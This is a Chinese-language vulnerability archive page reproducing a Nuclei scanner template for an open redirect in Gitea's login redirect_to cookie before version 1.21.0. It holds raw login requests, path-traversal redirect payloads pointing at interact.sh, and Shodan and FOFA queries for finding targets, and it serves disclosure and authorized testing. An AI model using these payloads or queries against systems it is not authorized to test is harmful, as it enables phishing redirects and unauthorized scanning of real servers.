---
title: 'gitea-open-redirect-bypass: Gitea < 1.21.0 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: gitea
product: Gitea
published: '2026-05-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gitea/gitea-open-redirect-bypass.yaml
biupoc_url: https://poc.biu.life/ti/CaEM6dqF-MWo50F917jNqOhOYCbQu7ufIv4RYekvRCCORaM8l73MPwc4riq1UhF_x1DMJ9mvJRw2OYSIzxZKtX11Lr3rIte8KL0
references:
- https://cve.imfht.com/poc_detail/e36ea7f949a34f35759d9af262179479ceff30ef?lang=en
- https://pentest-tools.com/vulnerabilities-exploits/gitea-1210-open-redirect_29237
- https://s4e.io/tools/gitea-open-redirect-scanner
- https://github.com/go-gitea/gitea/blob/main/CHANGELOG.md
- https://blog.gitea.com/release-of-1.21.0/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.3
---

# gitea-open-redirect-bypass: Gitea < 1.21.0 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CaEM6dqF-MWo50F917jNqOhOYCbQu7ufIv4RYekvRCCORaM8l73MPwc4riq1UhF_x1DMJ9mvJRw2OYSIzxZKtX11Lr3rIte8KL0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Gitea
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

Gitea before version 1.21.0 is affected by URL Redirection to Untrusted Site ('Open Redirect') via internal URLs. The vulnerability exists in the redirect_to parameter used on the login page (/user/login). Due to improper validation of the redirect URL, an attacker can craft a malicious link that redirects authenticated users to an arbitrary external website after login.

## PoC

```yaml
id: gitea-open-redirect-bypass

info:
  name: Gitea < 1.21.0 - Open Redirect
  author: ritikchaddha
  severity: medium
  description: |
    Gitea before version 1.21.0 is affected by URL Redirection to Untrusted Site ('Open Redirect') via internal URLs. The vulnerability exists in the redirect_to parameter used on the login page (/user/login). Due to improper validation of the redirect URL, an attacker can craft a malicious link that redirects authenticated users to an arbitrary external website after login.
  impact: |
    An attacker can exploit this vulnerability to redirect users to malicious websites, leading to phishing attacks or the theft of sensitive information.
  remediation: |
    Upgrade Gitea to version 1.21.0 or later to fix the open redirect vulnerability.
  reference:
    - https://github.com/go-gitea/gitea/issues/36660
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
    epss-score: 0.07331
    epss-percentile: 0.91712
    cpe: cpe:2.3:a:gitea:gitea:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: gitea
    product: gitea
    shodan-query:
      - title:"Gitea"
      - http.html:"powered by gitea version"
      - http.title:"gitea"
      - cpe:"cpe:2.3:a:gitea:gitea"
    fofa-query:
      - body="powered by gitea version"
      - title="gitea"
    google-query: intitle:"gitea"
  tags: redirect,gitea,bypass

http:
  - raw:
      - |
        GET /user/login HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /user/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: redirect_to={{redirect}}

        _csrf={{csrf}}&user_name={{username}}&password={{url_encode(password)}}

    payloads:
      redirect:
        - /a/../\interact.sh
        - /a/../%5cinteract.sh

    matchers-condition: and
    matchers:
      - type: regex
        part: header_2
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$'

      - type: status
        status:
          - 302

    extractors:
      - type: regex
        name: csrf
        group: 1
        regex:
          - 'name="_csrf" value="(.*)"'
        internal: true
# digest: 490a00463044022005dc26c685d4821c1a170fef90c786c69c750d4d72d42b9ea68f78b967c09ea7022032aea0feb568f859ff9e16104865c724cca37897b6d32864b1fb9d83c196a210:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gitea-open-redirect-bypass-gitea-1-21-0-open-redirect.yaml`](../../pocs/2026/2026_gitea-open-redirect-bypass-gitea-1-21-0-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/gitea/gitea-open-redirect-bypass.yaml
- https://cve.imfht.com/poc_detail/e36ea7f949a34f35759d9af262179479ceff30ef?lang=en
- https://pentest-tools.com/vulnerabilities-exploits/gitea-1210-open-redirect_29237
- https://s4e.io/tools/gitea-open-redirect-scanner
- https://github.com/go-gitea/gitea/blob/main/CHANGELOG.md
- https://blog.gitea.com/release-of-1.21.0/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.3
